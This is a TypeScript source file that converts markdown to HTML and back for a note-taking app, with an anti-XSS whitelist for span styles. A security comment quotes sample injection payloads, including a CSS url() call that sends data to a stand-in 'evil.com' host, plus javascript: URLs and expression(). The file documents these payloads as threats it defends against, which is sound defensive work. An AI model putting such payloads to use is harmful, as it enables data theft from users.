// ─────────────────────────────────────────────────
//  Markdown → HTML  (regex-based, MVP)
// ─────────────────────────────────────────────────

// ─────────────────────────────────────────────────
//  SECURITY: Span style whitelist (anti-XSS)
// ─────────────────────────────────────────────────

/**
 * Only these CSS properties are allowed inside <span style="...">.
 * Each property has a regex that validates the value format.
 *
 * WHY: The markdownToHtml converter "protects" <span style> tags from HTML
 * entity escaping so they survive the conversion. Without validation, an
 * attacker could inject arbitrary HTML/CSS via crafted note content:
 *   - CSS injection: expression(), url('javascript:...'), -moz-binding
 *   - UI redress: position:fixed + z-index overlay
 *   - Data exfil: background:url('https://evil.com/?data=...')
 *
 * By whitelisting only font-size and line-height with strict value patterns,
 * none of these attacks are possible.
 */
const ALLOWED_STYLE_PROPERTIES: Record<string, RegExp> = {
  'font-size': /^[\d.]+(px|em|rem|%|pt|vw|vh)$/,
  'line-height': /^[\d.]+(px|em|rem|%)?$/,
};

/**
 * Sanitize a CSS style attribute string.
 * Keeps only whitelisted property:value pairs.
 * Returns sanitized style string, or empty string if nothing is allowed.
 */
function sanitizeStyleAttribute(rawStyle: string): string {
  const result: string[] = [];

  const declarations = rawStyle
    .split(';')
    .map((d) => d.trim())
    .filter(Boolean);

  for (const declaration of declarations) {
    const colonIdx = declaration.indexOf(':');
    if (colonIdx === -1) continue;

    const property = declaration.substring(0, colonIdx).trim().toLowerCase();
    const value = declaration.substring(colonIdx + 1).trim().toLowerCase();

    const allowedPattern = ALLOWED_STYLE_PROPERTIES[property];
    if (allowedPattern && allowedPattern.test(value)) {
      // Reconstruct with normalized casing to prevent obfuscation
      result.push(`${property}: ${value}`);
    }
  }

  return result.join('; ');
}

export const markdownToHtml = (markdown: string): string => {
    if (!markdown) return '';

    let html = markdown;

    // ── Pre-processing: Protect SAFE span style tags ──
    // SECURITY: Only spans with whitelisted CSS properties survive.
    // Spans with disallowed properties are NOT protected and will be
    // HTML-escaped in the next step (safe fallback).
    const protectedTags: string[] = [];
    html = html.replace(/<span\s+style="([^"]+)">/gi, (_match, rawStyle: string) => {
        const sanitizedStyle = sanitizeStyleAttribute(rawStyle);
        if (!sanitizedStyle) {
            // No allowed properties → don't protect → will be escaped below
            return _match;
        }
        protectedTags.push(`<span style="${sanitizedStyle}">`);
        return `__PROTECTED_SPAN_OPEN_${protectedTags.length - 1}__`;
    });
    html = html.replace(/<\/span>/gi, () => {
        protectedTags.push('</span>');
        return `__PROTECTED_SPAN_CLOSE_${protectedTags.length - 1}__`;
    });

    // Escape HTML entities (except our protected placeholders)
    html = html
        .replace(/&/g, '&amp;')
        .replace(/</g, '&lt;')
        .replace(/>/g, '&gt;');

    // Restore protected tags
    html = html.replace(/__PROTECTED_SPAN_OPEN_(\d+)__/g, (_, index) => protectedTags[parseInt(index)]);
    html = html.replace(/__PROTECTED_SPAN_CLOSE_(\d+)__/g, (_, index) => protectedTags[parseInt(index)]);

    // ── Block elements FIRST (while \n still exists for ^ $ anchors) ──

    // Headers (largest first so ### doesn't eat ######)
    // Removed H5/H6 as per requirement
    html = html
        .replace(/^####\s+(.*$)/gim, '<h4>$1</h4>')
        .replace(/^###\s+(.*$)/gim, '<h3>$1</h3>')
        .replace(/^##\s+(.*$)/gim, '<h2>$1</h2>')
        .replace(/^#\s+(.*$)/gim, '<h1>$1</h1>');

    // Lists (still before \n removal so ^ works per-line)
    html = html.replace(/^\s*-\s+(.*$)/gim, '<ul><li>$1</li></ul>');
    html = html.replace(/^\s*\d+\.\s+(.*$)/gim, '<ol><li>$1</li></ol>');

    // Merge adjacent list wrappers: </ul>\n<ul> → (nothing)
    html = html.replace(/<\/ul>\n<ul>/gim, '');
    html = html.replace(/<\/ol>\n<ol>/gim, '');

    // Remove stray \n immediately after block-level closing tags
    html = html.replace(/<\/(h[1-4]|ul|ol)>\n/gim, '</$1>');

    // ── Inline elements ──

    // Links: [text](url) -> <a href="url" target="_blank" rel="noopener noreferrer">text</a>
    // Improved regex to handle balanced parentheses in URLs like wikipedia
    html = html.replace(/\[([^\]]+)\]\(([^)]+(?:\([^)]+\)[^)]*)*)\)/g, (_match, text: string, url: string) => {
        const trimmedUrl = url.trim();
        // A colon before any / ? # means the url carries a scheme; relative urls have none.
        const hasScheme = /^[^/?#]*:/.test(trimmedUrl);
        if (hasScheme && !/^(?:https?:|mailto:)/i.test(trimmedUrl)) return text;
        const safeUrl = trimmedUrl.replace(/"/g, '&quot;').replace(/'/g, '&#39;');
        return `<a href="${safeUrl}" target="_blank" rel="noopener noreferrer">${text}</a>`;
    });

    // ── Bare URLs ──
    // Protect existing <a> tags so we don't double-link inside hrefs or existing anchors
    const protectedAnchors: string[] = [];
    html = html.replace(/<a\b[^>]*>[\s\S]*?<\/a>/gi, (match) => {
        protectedAnchors.push(match);
        return `__PROTECTED_ANCHOR_${protectedAnchors.length - 1}__`;
    });

    // Convert bare URLs to links
    html = html.replace(/(https?:\/\/[^\s<"']+)/g, '<a href="$1" target="_blank" rel="noopener noreferrer">$1</a>');

    // Restore anchors
    html = html.replace(/__PROTECTED_ANCHOR_(\d+)__/g, (_, index) => protectedAnchors[parseInt(index)]);

    html = html
        .replace(/\*\*\*(.+?)\*\*\*/gim, '<b><i>$1</i></b>')
        .replace(/\*\*(.+?)\*\*/gim, '<b>$1</b>')
        .replace(/\*(.+?)\*/gim, '<i>$1</i>');

    // ── Line breaks LAST ──
    html = html.replace(/\n/gim, '<br>');

    return html;
};


// ─────────────────────────────────────────────────
//  HTML → Markdown  (DOM-based recursive traversal)
// ─────────────────────────────────────────────────
export const htmlToMarkdown = (html: string): string => {
    if (!html) return '';

    const tempDiv = document.createElement('div');
    tempDiv.innerHTML = html;

    const processNode = (node: Node): string => {
        // Plain text → return as-is
        if (node.nodeType === Node.TEXT_NODE) {
            return node.textContent || '';
        }

        if (node.nodeType !== Node.ELEMENT_NODE) return '';

        const el = node as HTMLElement;

        // Recursively process children first
        let content = '';
        el.childNodes.forEach(child => {
            content += processNode(child);
        });

        switch (el.tagName.toLowerCase()) {
            // ── Headings ──
            case 'h1': return `# ${content.trim()}\n`;
            case 'h2': return `## ${content.trim()}\n`;
            case 'h3': return `### ${content.trim()}\n`;
            case 'h4': return `#### ${content.trim()}\n`;
            // H5/H6 are downgraded to H4 to limit heading depth in exported markdown,
            // since deeply nested headings add visual noise without aiding structure.
            case 'h5': return `#### ${content.trim()}\n`;
            case 'h6': return `#### ${content.trim()}\n`;

            // ── Inline formatting ──
            case 'b':
            case 'strong':
                return `**${content}**`;
            case 'i':
            case 'em':
                return `*${content}*`;
            case 'u':
                return content; // No markdown equivalent

            // ── Links ──
            case 'a': {
                const href = el.getAttribute('href');
                if (href) {
                    return `[${content}](${href})`;
                }
                return content;
            }

            // ── <span style="..."> for Font Size / Line Height ──
            case 'span': {
                // 1. Strip empty/whitespace-only spans
                if (!content.trim()) return content;

                const style = el.getAttribute('style');
                // If no style, it's useless wrapper
                if (!style) return content;

                // SECURITY: Sanitize style attribute before passing through
                const sanitizedStyle = sanitizeStyleAttribute(style);
                if (!sanitizedStyle) return content;

                const hasFontSize = sanitizedStyle.includes('font-size');
                const hasLineHeight = sanitizedStyle.includes('line-height');

                if (hasFontSize || hasLineHeight) {
                    // Deduplicate nested spans: if the inner content is already wrapped
                    // in a <span> with the same style properties, skip the outer wrapper
                    // to avoid redundant inline styles in the output.
                    const innerSpanMatch = content.match(/^<span style="([^"]+)">([\s\S]*)<\/span>$/i);
                    if (innerSpanMatch) {
                        const innerStyle = innerSpanMatch[1];

                        const innerHasFontSize = innerStyle.includes('font-size');
                        const innerHasLineHeight = innerStyle.includes('line-height');

                        if ((hasFontSize && innerHasFontSize) || (hasLineHeight && innerHasLineHeight)) {
                            if (hasLineHeight && !hasFontSize && innerHasLineHeight && !innerHasFontSize) {
                                return content;
                            }
                            if (hasFontSize && !hasLineHeight && innerHasFontSize && !innerHasLineHeight) {
                                return content;
                            }
                        }
                    }

                    return `<span style="${sanitizedStyle}">${content}</span>`;
                }

                return content;
            }

            // ── Block containers ──
            case 'div':
                if (content.trim() === '' || content === '\n') return '\n';
                return `${content}\n`;
            case 'p':
                return `${content}\n\n`;
            case 'br':
                return '\n';

            // ── Lists ──
            case 'li': {
                const parent = el.parentElement;
                if (parent && parent.tagName.toLowerCase() === 'ol') {
                    const index = Array.from(parent.children).indexOf(el) + 1;
                    return `${index}. ${content.trim()}\n`;
                }
                return `- ${content.trim()}\n`;
            }
            case 'ul':
            case 'ol':
                return content; // <li> children handle their own prefixes

            default:
                return content;
        }
    };

    // Collapse 3+ newlines into 2, then trim
    return processNode(tempDiv).replace(/\n{3,}/g, '\n\n').trim();
};

/**
 * Strips HTML styles (spans) from the markdown content, returning "clean" text/basic markdown.
 * Used when switching from Rich Text -> Plain Text to avoid clutter.
 */
export const sanitizeMarkdown = (markdown: string): string => {
    if (!markdown) return '';

    let cleaned = markdown;

    let hasSpans = true;
    while (hasSpans) {
        const original = cleaned;
        cleaned = cleaned.replace(/<span\s+style="[^"]+">([\s\S]*?)<\/span>/gi, '$1');
        if (cleaned === original) hasSpans = false;
    }

    return cleaned;
};

/**
 * Strips markdown syntax to return plain text.
 * Useful for sidebar previews.
 */
export const stripMarkdown = (markdown: string): string => {
    if (!markdown) return '';
    try {
        // reuse the existing markdown parsing logic
        const html = markdownToHtml(markdown);
        // use DOM parser to extract text
        const temp = document.createElement('div');
        temp.innerHTML = html;
        return temp.textContent || temp.innerText || '';
    } catch {
        return markdown;
    }
};
